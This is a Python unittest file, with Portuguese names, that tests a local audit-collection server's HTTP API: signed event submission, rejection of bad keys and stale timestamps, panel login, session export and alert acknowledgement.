class TestHTTP(unittest.TestCase):
    """Sobe a central de verdade (HTTP local) e fala com ela como o agente fala."""

    @classmethod
    def setUpClass(cls):
        cls.n, cls.d = nucleo_novo()
        ce.Manipulador.nucleo = cls.n
        cls.srv = ce.Servidor(("127.0.0.1", 0), ce.Manipulador)
        threading.Thread(target=cls.srv.serve_forever, daemon=True).start()
        cls.url = "http://127.0.0.1:%d" % cls.srv.server_address[1]

    @classmethod
    def tearDownClass(cls):
        cls.srv.shutdown()

    def central(self, chave="k"):
        return ag.Central({"central": self.url, "host": "srv1", "chave": chave, "ca": ""})

    def test_envio_assinado(self):
        sp = ag.Spool(os.path.join(self.d, "h.db"), "srv1")
        evs = lote(sp, [{"tipo": "exec", "ts": time.time(), "cmd": "whoami", "auid": 1000, "usuario": "vinicius"}])
        r = self.central().post("/api/v1/eventos", {"host": "srv1", "eventos": evs})
        self.assertTrue(r["ok"])

    def test_chave_errada_recusada(self):
        with self.assertRaises(urllib.error.HTTPError) as e:
            self.central("chave-errada").post("/api/v1/pulso", {"host": "srv1"})
        self.assertEqual(e.exception.code, 401)

    def test_timestamp_velho_recusado(self):
        corpo = b'{"host":"srv1"}'
        ts = str(int(time.time()) - 3600)
        ass = hmac.new(b"k", ts.encode() + b"\nsrv1\n" + corpo, hashlib.sha256).hexdigest()
        req = urllib.request.Request(self.url + "/api/v1/pulso", data=corpo, method="POST",
                                     headers={"X-Host": "srv1", "X-Timestamp": ts, "X-Assinatura": ass})
        with self.assertRaises(urllib.error.HTTPError) as e:
            urllib.request.urlopen(req)
        self.assertEqual(e.exception.code, 401)

    def test_painel_exige_login(self):
        with self.assertRaises(urllib.error.HTTPError) as e:
            urllib.request.urlopen(self.url + "/api/v1/eventos")
        self.assertEqual(e.exception.code, 401)
        req = urllib.request.Request(self.url + "/api/v1/login", method="POST",
                                     data=json.dumps({"usuario": "admin", "senha": "senha-de-teste-123"}).encode())
        with urllib.request.urlopen(req) as r:
            cookie = r.headers["Set-Cookie"].split(";")[0]
        req = urllib.request.Request(self.url + "/api/v1/resumo", headers={"Cookie": cookie})
        with urllib.request.urlopen(req) as r:
            self.assertIn("servidores", json.loads(r.read()))

    def test_painel_exporta_investigacao(self):
        sp = ag.Spool(os.path.join(self.d, "x.db"), "srv1")
        self.n.receber_eventos(self.n.db.um("SELECT * FROM hosts WHERE nome='srv1'"), {"host": "srv1", "eventos": lote(sp, [
            {"tipo": "exec", "ts": time.time(), "cmd": "id", "argv": ["id"], "auid": 1000, "usuario": "vinicius", "ses": 77,
             "boot_id": "bx", "pid": 5, "ppid": 4, "tty": "pts0"}])})
        caminho = "/api/v1/sessao/exportar?host=srv1&ses=77&formato=html"
        with self.assertRaises(urllib.error.HTTPError) as e:
            urllib.request.urlopen(self.url + caminho)
        self.assertEqual(e.exception.code, 401)
        req = urllib.request.Request(self.url + "/api/v1/login", method="POST",
                                     data=json.dumps({"usuario": "admin", "senha": "senha-de-teste-123"}).encode())
        with urllib.request.urlopen(req) as r:
            cookie = r.headers["Set-Cookie"].split(";")[0]
        with urllib.request.urlopen(urllib.request.Request(self.url + caminho, headers={"Cookie": cookie})) as r:
            self.assertIn("attachment", r.headers["Content-Disposition"])
            self.assertIn("investigacao-srv1-sessao77-", r.headers["Content-Disposition"])
            self.assertIn("por admin", r.read().decode())
        with self.assertRaises(urllib.error.HTTPError) as e:
            urllib.request.urlopen(urllib.request.Request(self.url + caminho.replace("77", "78"), headers={"Cookie": cookie}))
        self.assertEqual(e.exception.code, 404)

    def test_painel_reconhece_e_define_regras(self):
        req = urllib.request.Request(self.url + "/api/v1/login", method="POST",
                                     data=json.dumps({"usuario": "admin", "senha": "senha-de-teste-123"}).encode())
        with urllib.request.urlopen(req) as r:
            cookie = r.headers["Set-Cookie"].split(";")[0]

        def post(caminho, corpo, painel=True):
            h = {"Cookie": cookie, "Content-Type": "application/json"}
            if painel:
                h["X-Requested-With"] = "painel"
            req = urllib.request.Request(self.url + caminho, method="POST", data=json.dumps(corpo).encode(), headers=h)
            with urllib.request.urlopen(req) as r:
                return json.loads(r.read())

        with self.n.db.escrita:
            for i in range(2):
                self.n.alertar("media", "teste_painel", "x%d" % i, host="srv1")
        with self.assertRaises(urllib.error.HTTPError) as e:
            post("/api/v1/alertas/reconhecer", {"filtro": {"regra": "teste_painel"}}, painel=False)
        self.assertEqual(e.exception.code, 403)
        r = post("/api/v1/alertas/reconhecer", {"filtro": {"regra": "teste_painel", "host": "srv1"}, "nota": "ok"})
        self.assertEqual(r["alterados"], 2)
        a = self.n.alertas({"regra": "teste_painel"})[0]
        self.assertEqual(a["reconhecido_por"], "admin")
        post("/api/v1/alertas/%d/reabrir" % a["id"], {})
        self.assertEqual(len(self.n.alertas({"regra": "teste_painel", "pendentes": "1"})), 1)
        r = post("/api/v1/hosts/srv1/regras-esperadas", {"valor": 27})
        self.assertEqual(r["regras_esperadas"], 27)


if __name__ == "__main__":
    unittest.main()
